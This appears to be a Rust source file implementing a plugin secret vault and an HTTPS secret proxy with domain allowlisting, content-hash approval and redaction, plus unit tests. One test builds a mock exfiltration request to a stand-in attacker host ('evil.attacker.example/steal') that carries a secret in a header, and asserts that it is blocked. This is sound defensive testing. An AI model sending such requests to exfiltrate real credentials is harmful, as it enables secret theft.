pub struct InMemorySecretVault {
    secrets: BTreeMap<String, SecretValue>,
}

impl InMemorySecretVault {
    /// Creates an empty in-memory secret vault.
    #[must_use]
    pub const fn new() -> Self {
        Self {
            secrets: BTreeMap::new(),
        }
    }

    /// Inserts or replaces a secret under slot `name`.
    pub fn insert(&mut self, name: impl Into<String>, value: impl Into<String>) {
        self.secrets.insert(name.into(), SecretValue::new(value));
    }
}

impl SecretVault for InMemorySecretVault {
    fn get_secret(&self, name: &str) -> Option<SecretValue> {
        self.secrets.get(name).cloned()
    }
}

impl fmt::Debug for InMemorySecretVault {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let mut map = f.debug_map();
        for key in self.secrets.keys() {
            map.entry(key, &REDACTED_MARKER);
        }
        map.finish()
    }
}

/// Outbound HTTP request template supplied by a plugin containing zero
/// plaintext secrets — only `{{secret:name}}` placeholders.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct OutboundHttpRequest {
    /// HTTP verb (`GET`, `POST`, `PUT`, `PATCH`, `DELETE`).
    pub method: String,
    /// HTTPS URL whose path/query may contain `{{secret:name}}` placeholders.
    pub url: String,
    /// Header pairs whose values may contain `{{secret:name}}` placeholders.
    pub headers: Vec<(String, String)>,
    /// Optional request body.
    pub body: Option<String>,
}

/// Host-only resolved HTTP request produced by [`SecretProxy::prepare_request`].
///
/// Plugins NEVER receive a [`ResolvedHttpRequest`]. Its `Debug` implementation
/// redacts every injected secret value, and [`Self::scrub_for_plugin`] removes
/// any echoed secret values before returning a response to plugin memory.
#[derive(Clone)]
pub struct ResolvedHttpRequest {
    method: String,
    host: String,
    url: String,
    headers: Vec<(String, String)>,
    body: Option<String>,
    injected_secret_names: Vec<String>,
    secret_values_for_redaction: Vec<String>,
}

impl ResolvedHttpRequest {
    /// Validated HTTP method.
    #[must_use]
    pub fn method(&self) -> &str {
        &self.method
    }

    /// Canonical lowercase approved HTTPS host.
    #[must_use]
    pub fn host(&self) -> &str {
        &self.host
    }

    /// Names of secrets injected into this request (never their values).
    #[must_use]
    pub fn injected_secret_names(&self) -> &[String] {
        &self.injected_secret_names
    }

    /// Executes a host-side HTTP transport closure with the resolved URL,
    /// headers, and optional body without exposing plaintext secrets back to
    /// plugin memory.
    pub fn with_host_transport<R>(
        &self,
        transport: impl FnOnce(&str, &str, &[(String, String)], Option<&str>) -> R,
    ) -> R {
        transport(&self.method, &self.url, &self.headers, self.body.as_deref())
    }

    /// Scrubs any accidental reflection of injected secret values (e.g. from
    /// echo endpoints or error messages) before returning text to plugin memory.
    #[must_use]
    pub fn scrub_for_plugin(&self, text: &str) -> String {
        let mut scrubbed = text.to_owned();
        for secret in &self.secret_values_for_redaction {
            if !secret.is_empty() {
                scrubbed = scrubbed.replace(secret, REDACTED_MARKER);
            }
        }
        scrubbed
    }
}

impl fmt::Debug for ResolvedHttpRequest {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let safe_url = self.scrub_for_plugin(&self.url);
        let safe_headers: Vec<(&str, String)> = self
            .headers
            .iter()
            .map(|(k, v)| (k.as_str(), self.scrub_for_plugin(v)))
            .collect();
        let safe_body = self.body.as_deref().map(|b| self.scrub_for_plugin(b));
        f.debug_struct("ResolvedHttpRequest")
            .field("method", &self.method)
            .field("host", &self.host)
            .field("url", &safe_url)
            .field("headers", &safe_headers)
            .field("body", &safe_body)
            .field("injected_secret_names", &self.injected_secret_names)
            .finish()
    }
}

/// Host proxy substituting `{{secret:name}}` placeholders into outbound HTTPS
/// headers and URLs strictly after validating domain allowlist, secret slot
/// approval, and script SHA-256 content hash.
pub struct SecretProxy<'a> {
    vault: &'a dyn SecretVault,
}

impl<'a> SecretProxy<'a> {
    /// Creates a secret proxy backed by `vault`.
    #[must_use]
    pub fn new(vault: &'a dyn SecretVault) -> Self {
        Self { vault }
    }

    /// Validates `request` against `approvals` (bound to `current_content_hash`)
    /// and resolves any `{{secret:name}}` placeholders in headers or URL
    /// path/query into a host-only [`ResolvedHttpRequest`].
    ///
    /// # Errors
    ///
    /// Returns [`SecretProxyError`] if the URL is not `https://`, contains
    /// userinfo or secret placeholders in the host, contacts an unapproved
    /// domain, has an invalidated content hash, references an unapproved secret
    /// slot, or if the secret is missing from the host vault.
    pub fn prepare_request(
        &self,
        plugin_id: &str,
        current_content_hash: &str,
        approvals: &PluginApprovalStore,
        request: &OutboundHttpRequest,
    ) -> Result<ResolvedHttpRequest, SecretProxyError> {
        let method = validate_http_method(&request.method)?;
        let (host, prefix_end) = parse_https_host(&request.url)?;
        let record = approvals.verify_domain_allowed(plugin_id, &host, current_content_hash)?;

        let url_origin = &request.url[..prefix_end];
        let url_rest = &request.url[prefix_end..];

        let mut injected_names = Vec::new();
        let mut redaction_values = Vec::new();

        let resolved_rest = self.substitute_placeholders(
            plugin_id,
            current_content_hash,
            approvals,
            record,
            url_rest,
            &mut injected_names,
            &mut redaction_values,
        )?;
        let resolved_url = format!("{url_origin}{resolved_rest}");

        let mut resolved_headers = Vec::with_capacity(request.headers.len());
        for (name, value) in &request.headers {
            if name.trim().is_empty()
                || name.contains('\r')
                || name.contains('\n')
                || name.contains(':')
                || name.contains("{{")
            {
                return Err(SecretProxyError::InvalidPlaceholder(format!(
                    "unsafe HTTP header name '{name}'"
                )));
            }
            if value.contains('\r') || value.contains('\n') {
                return Err(SecretProxyError::InvalidPlaceholder(format!(
                    "HTTP header '{name}' contains forbidden CR/LF characters"
                )));
            }
            let resolved_val = self.substitute_placeholders(
                plugin_id,
                current_content_hash,
                approvals,
                record,
                value,
                &mut injected_names,
                &mut redaction_values,
            )?;
            resolved_headers.push((name.clone(), resolved_val));
        }

        if let Some(body) = &request.body
            && body.contains("{{secret:")
        {
            return Err(SecretProxyError::InvalidPlaceholder(
                "{{secret:name}} placeholders are only permitted in HTTPS headers and URL path/query"
                    .to_owned(),
            ));
        }

        Ok(ResolvedHttpRequest {
            method,
            host,
            url: resolved_url,
            headers: resolved_headers,
            body: request.body.clone(),
            injected_secret_names: injected_names,
            secret_values_for_redaction: redaction_values,
        })
    }

    #[allow(clippy::too_many_arguments)]
    fn substitute_placeholders(
        &self,
        plugin_id: &str,
        current_content_hash: &str,
        approvals: &PluginApprovalStore,
        record: &PluginApprovalRecord,
        input: &str,
        injected_names: &mut Vec<String>,
        redaction_values: &mut Vec<String>,
    ) -> Result<String, SecretProxyError> {
        let mut out = String::with_capacity(input.len());
        let mut rest = input;
        while let Some(start) = rest.find("{{secret:") {
            out.push_str(&rest[..start]);
            let after_prefix = &rest[start + "{{secret:".len()..];
            let Some(end) = after_prefix.find("}}") else {
                return Err(SecretProxyError::InvalidPlaceholder(
                    "unterminated '{{secret:' placeholder".to_owned(),
                ));
            };
            let secret_name = &after_prefix[..end];
            validate_secret_name(secret_name)?;

            // Enforce both `secrets.proxy` permission + content hash + explicit secret slot approval.
            let _ = approvals.verify_high_risk_permission(
                plugin_id,
                "secrets.proxy",
                current_content_hash,
            )?;
            if !record.approved_secrets.contains(secret_name) {
                return Err(SecretProxyError::Security(
                    PluginSecurityError::NotApproved {
                        plugin_id: plugin_id.to_owned(),
                        scope: format!("secret:{secret_name}"),
                    },
                ));
            }
            let secret = self.vault.get_secret(secret_name).ok_or_else(|| {
                SecretProxyError::SecretNotFound {
                    name: secret_name.to_owned(),
                }
            })?;
            let plaintext = secret.expose();
            if plaintext.contains('\r') || plaintext.contains('\n') {
                return Err(SecretProxyError::InvalidPlaceholder(format!(
                    "secret '{secret_name}' contains forbidden CR/LF characters"
                )));
            }
            out.push_str(plaintext);
            if !injected_names.iter().any(|n| n == secret_name) {
                injected_names.push(secret_name.to_owned());
            }
            if !redaction_values.iter().any(|v| v == plaintext) {
                redaction_values.push(plaintext.to_owned());
            }
            rest = &after_prefix[end + 2..];
        }
        out.push_str(rest);
        Ok(out)
    }
}

fn validate_sha256_hex(hash: &str) -> Result<(), PluginSecurityError> {
    if hash.len() != 64 || !hash.bytes().all(|b| b.is_ascii_hexdigit()) {
        return Err(PluginSecurityError::InvalidField {
            field: "content_hash",
            reason: "content hash must be a 64-character SHA-256 hex digest".to_owned(),
        });
    }
    Ok(())
}

fn normalize_domain(domain: &str) -> Result<String, PluginSecurityError> {
    let trimmed = domain.trim().to_ascii_lowercase();
    if trimmed.is_empty()
        || trimmed.len() > 253
        || trimmed.contains("://")
        || trimmed.contains('/')
        || trimmed.contains('@')
        || trimmed.contains('*')
        || trimmed.contains("{{")
        || trimmed.chars().any(|c| c.is_whitespace() || c.is_control())
    {
        return Err(PluginSecurityError::InvalidField {
            field: "allowed_domains",
            reason: format!("invalid domain '{domain}' (must be an exact lowercase hostname)"),
        });
    }
    for label in trimmed.split('.') {
        if label.is_empty()
            || label.len() > 63
            || label.starts_with('-')
            || label.ends_with('-')
            || !label
                .bytes()
                .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
        {
            return Err(PluginSecurityError::InvalidField {
                field: "allowed_domains",
                reason: format!("invalid hostname label in domain '{domain}'"),
            });
        }
    }
    Ok(trimmed)
}

fn validate_secret_name(name: &str) -> Result<(), PluginSecurityError> {
    if name.is_empty()
        || name.len() > 64
        || !name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
    {
        return Err(PluginSecurityError::InvalidField {
            field: "secrets",
            reason: format!("invalid secret slot name '{name}'"),
        });
    }
    Ok(())
}

fn validate_http_method(method: &str) -> Result<String, SecretProxyError> {
    let upper = method.trim().to_ascii_uppercase();
    if matches!(
        upper.as_str(),
        "GET" | "POST" | "PUT" | "PATCH" | "DELETE" | "HEAD"
    ) {
        Ok(upper)
    } else {
        Err(SecretProxyError::InvalidUrl(format!(
            "unsupported HTTP method '{method}'"
        )))
    }
}

fn parse_https_host(url: &str) -> Result<(String, usize), SecretProxyError> {
    if url.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return Err(SecretProxyError::InvalidUrl(
            "URL must not contain whitespace or control characters".to_owned(),
        ));
    }
    let Some(after_scheme) = url.strip_prefix("https://") else {
        return Err(SecretProxyError::InvalidUrl(
            "only https:// URLs are allowed for proxied plugin HTTP requests".to_owned(),
        ));
    };
    let authority_end = after_scheme
        .find(['/', '?', '#'])
        .unwrap_or(after_scheme.len());
    let authority = &after_scheme[..authority_end];
    if authority.is_empty() {
        return Err(SecretProxyError::InvalidUrl(
            "URL missing host authority".to_owned(),
        ));
    }
    if authority.contains('@') {
        return Err(SecretProxyError::InvalidUrl(
            "URL userinfo ('user:pass@host') is forbidden".to_owned(),
        ));
    }
    if authority.contains("{{") || authority.contains("}}") {
        return Err(SecretProxyError::InvalidPlaceholder(
            "{{secret:name}} placeholders are forbidden inside the URL host".to_owned(),
        ));
    }
    let host_part = match authority.split_once(':') {
        Some((h, port)) => {
            if port != "443" && (port.is_empty() || !port.bytes().all(|b| b.is_ascii_digit())) {
                return Err(SecretProxyError::InvalidUrl(format!(
                    "invalid port '{port}' in URL"
                )));
            }
            h
        }
        None => authority,
    };
    let host =
        normalize_domain(host_part).map_err(|err| SecretProxyError::InvalidUrl(err.to_string()))?;
    Ok((host, "https://".len() + authority_end))
}

fn string_set_to_json(set: &BTreeSet<String>) -> JsonValue {
    JsonValue::Array(set.iter().cloned().map(JsonValue::String).collect())
}

fn json_to_string_set(val: Option<&JsonValue>) -> Result<BTreeSet<String>, PluginSecurityError> {
    let Some(val) = val else {
        return Ok(BTreeSet::new());
    };
    let Some(items) = val.as_array() else {
        return Err(PluginSecurityError::Store(
            "expected JSON array of strings in approval record".to_owned(),
        ));
    };
    let mut set = BTreeSet::new();
    for item in items {
        let Some(s) = item.as_str() else {
            return Err(PluginSecurityError::Store(
                "expected string item in approval array".to_owned(),
            ));
        };
        set.insert(s.to_owned());
    }
    Ok(set)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sha256_matches_nist_fips_180_4_vectors() {
        assert_eq!(
            sha256_hex(b""),
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(
            sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(
            sha256_hex(b"abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq"),
            "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1"
        );
    }

    #[test]
    fn approval_store_persists_atomically_and_invalidates_high_risk_grants_on_script_edit() {
        let dir = tempfile::tempdir().unwrap();
        let store_path = dir.path().join("security/plugin-approvals.json");

        let plugin_dir = dir.path().join("plugins/translator");
        std::fs::create_dir_all(&plugin_dir).unwrap();
        std::fs::write(plugin_dir.join("plugin.toml"), "id = \"ext.translator\"\n").unwrap();
        std::fs::write(
            plugin_dir.join("init.js"),
            "export function run() { return 1; }\n",
        )
        .unwrap();

        let hash_v1 = hash_plugin_dir(&plugin_dir).unwrap();
        let request = ManifestPermissionRequest {
            permissions: vec![
                "doc.read".to_owned(),
                "net.http".to_owned(),
                "secrets.proxy".to_owned(),
                "fs.read_dir".to_owned(),
            ],
            allowed_dirs: vec![dir.path().display().to_string()],
            allowed_domains: vec!["api.example.com".to_owned()],
            allowed_commands: Vec::new(),
            requested_secrets: vec!["translate_token".to_owned()],
        };

        let mut store = PluginApprovalStore::load(&store_path).unwrap();
        // 1. Before approval -> NeedsApproval(NotYetApproved).
        assert!(matches!(
            store.evaluate_trust("ext.translator", &request, &hash_v1),
            TrustDecision::NeedsApproval {
                reason: ApprovalReason::NotYetApproved,
                ..
            }
        ));

        // 2. Record approval, persist atomically, reload from disk -> Allowed.
        store
            .record_approval(PluginApprovalRecord::from_request(
                "ext.translator",
                &hash_v1,
                &request,
                1_700_000_000,
            ))
            .unwrap();
        store.save().unwrap();

        let reloaded = PluginApprovalStore::load(&store_path).unwrap();
        assert_eq!(
            reloaded.evaluate_trust("ext.translator", &request, &hash_v1),
            TrustDecision::Allowed
        );
        assert!(
            reloaded
                .verify_domain_allowed("ext.translator", "API.EXAMPLE.COM", &hash_v1)
                .is_ok()
        );
        assert!(
            reloaded
                .verify_dir_allowed("ext.translator", "fs.read_dir", &plugin_dir, &hash_v1)
                .is_ok()
        );

        // 3. Edit a single byte in init.js -> hash changes -> ALL high-risk grants invalidated!
        std::fs::write(
            plugin_dir.join("init.js"),
            "export function run() { return 2; }\n",
        )
        .unwrap();
        let hash_v2 = hash_plugin_dir(&plugin_dir).unwrap();
        assert_ne!(hash_v1, hash_v2);

        match reloaded.evaluate_trust("ext.translator", &request, &hash_v2) {
            TrustDecision::NeedsApproval {
                reason,
                missing_domains,
                missing_dirs,
                missing_secrets,
                current_content_hash,
                approved_content_hash,
                ..
            } => {
                assert_eq!(reason, ApprovalReason::ContentHashChanged);
                assert_eq!(missing_domains, vec!["api.example.com"]);
                assert_eq!(missing_dirs.len(), 1);
                assert_eq!(missing_secrets, vec!["translate_token"]);
                assert_eq!(current_content_hash, hash_v2);
                assert_eq!(approved_content_hash.as_deref(), Some(hash_v1.as_str()));
            }
            other => panic!("expected ContentHashChanged, got {other:?}"),
        }
        assert!(matches!(
            reloaded.verify_domain_allowed("ext.translator", "api.example.com", &hash_v2),
            Err(PluginSecurityError::ContentHashMismatch { .. })
        ));
    }

    #[test]
    fn secret_proxy_enforces_domain_whitelist_hash_and_zero_leak_debug_and_scrub() {
        let secret_plaintext = "sk-live-ULTRA-SECRET-987654321";
        let mut vault = InMemorySecretVault::new();
        vault.insert("openai_key", secret_plaintext);

        // Vault Debug must NEVER leak secret plaintext.
        let vault_debug = format!("{vault:?}");
        assert!(!vault_debug.contains(secret_plaintext));
        assert!(vault_debug.contains(REDACTED_MARKER));

        let hash_v1 = sha256_hex(b"plugin-source-v1");
        let hash_v2 = sha256_hex(b"plugin-source-v2-tampered");

        let req_manifest = ManifestPermissionRequest {
            permissions: vec!["net.http".to_owned(), "secrets.proxy".to_owned()],
            allowed_dirs: Vec::new(),
            allowed_domains: vec!["api.openai.com".to_owned()],
            allowed_commands: Vec::new(),
            requested_secrets: vec!["openai_key".to_owned()],
        };
        let mut store = PluginApprovalStore::in_memory();
        store
            .record_approval(PluginApprovalRecord::from_request(
                "ext.ai",
                &hash_v1,
                &req_manifest,
                1_700_000_001,
            ))
            .unwrap();

        let proxy = SecretProxy::new(&vault);

        // 1. Approved HTTPS domain + valid hash injects secret ONLY inside host transport.
        let ok_req = OutboundHttpRequest {
            method: "POST".to_owned(),
            url: "https://api.openai.com/v1/responses?token={{secret:openai_key}}".to_owned(),
            headers: vec![(
                "Authorization".to_owned(),
                "Bearer {{secret:openai_key}}".to_owned(),
            )],
            body: Some(r#"{"prompt":"hello"}"#.to_owned()),
        };
        let resolved = proxy
            .prepare_request("ext.ai", &hash_v1, &store, &ok_req)
            .expect("approved request resolves");
        assert_eq!(resolved.host(), "api.openai.com");
        assert_eq!(resolved.injected_secret_names(), &["openai_key"]);

        // Debug output NEVER contains plaintext secret!
        let debug_str = format!("{resolved:?}");
        assert!(
            !debug_str.contains(secret_plaintext),
            "Debug leaked secret: {debug_str}"
        );
        assert!(debug_str.contains(REDACTED_MARKER));

        // Host transport receives real substituted header & URL.
        resolved.with_host_transport(|method, url, headers, _| {
            assert_eq!(method, "POST");
            assert!(url.contains(secret_plaintext));
            assert_eq!(headers[0].1, format!("Bearer {secret_plaintext}"));
        });

        // Response scrubber strips echoed secrets before returning to plugin memory!
        let echoed_body = format!("echoed header: Bearer {secret_plaintext}");
        let plugin_visible = resolved.scrub_for_plugin(&echoed_body);
        assert!(!plugin_visible.contains(secret_plaintext));
        assert!(plugin_visible.contains(REDACTED_MARKER));

        // 2. Unapproved domain MUST fail (exfiltration attempt blocked!).
        let exfil_req = OutboundHttpRequest {
            method: "POST".to_owned(),
            url: "https://evil.attacker.example/steal".to_owned(),
            headers: vec![("X-Key".to_owned(), "{{secret:openai_key}}".to_owned())],
            body: None,
        };
        assert!(matches!(
            proxy.prepare_request("ext.ai", &hash_v1, &store, &exfil_req),
            Err(SecretProxyError::Security(
                PluginSecurityError::DomainDenied { .. }
            ))
        ));

        // 3. Plaintext HTTP (non-HTTPS) MUST fail.
        let http_req = OutboundHttpRequest {
            method: "GET".to_owned(),
            url: "http://api.openai.com/v1/models".to_owned(),
            headers: Vec::new(),
            body: None,
        };
        assert!(matches!(
            proxy.prepare_request("ext.ai", &hash_v1, &store, &http_req),
            Err(SecretProxyError::InvalidUrl(_))
        ));

        // 4. Placeholder inside URL host MUST fail.
        let host_inject = OutboundHttpRequest {
            method: "GET".to_owned(),
            url: "https://{{secret:openai_key}}.api.openai.com/".to_owned(),
            headers: Vec::new(),
            body: None,
        };
        assert!(matches!(
            proxy.prepare_request("ext.ai", &hash_v1, &store, &host_inject),
            Err(SecretProxyError::InvalidPlaceholder(_))
        ));

        // 5. Tampered script hash MUST fail even on approved domain!
        assert!(matches!(
            proxy.prepare_request("ext.ai", &hash_v2, &store, &ok_req),
            Err(SecretProxyError::Security(
                PluginSecurityError::ContentHashMismatch { .. }
            ))
        ));
    }
}
